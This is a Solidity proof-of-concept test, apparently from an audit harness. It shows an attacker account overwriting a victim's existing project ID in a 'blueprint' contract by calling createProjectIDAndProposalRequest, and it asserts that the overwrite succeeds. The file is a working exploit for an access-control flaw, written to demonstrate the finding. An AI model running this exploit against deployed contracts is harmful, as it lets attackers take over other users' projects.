// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project-1");

        // Alice creates a project and associates a deployment request with it.
        vm.prank(alice);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");

        bytes32 aliceDeployBefore = blueprint.getLatestDeploymentRequestID(alice);
        assertTrue(aliceDeployBefore != bytes32(0), "setup: alice deployment request missing");

        // Bob tries to overwrite Alice's existing project via createProjectIDAndProposalRequest.
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            pid,
            "base64RecParam",
            "https://server.example"
        );
        bool ok = _bypass("overwriteExistingProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: attacker could not overwrite existing project");
    }
}
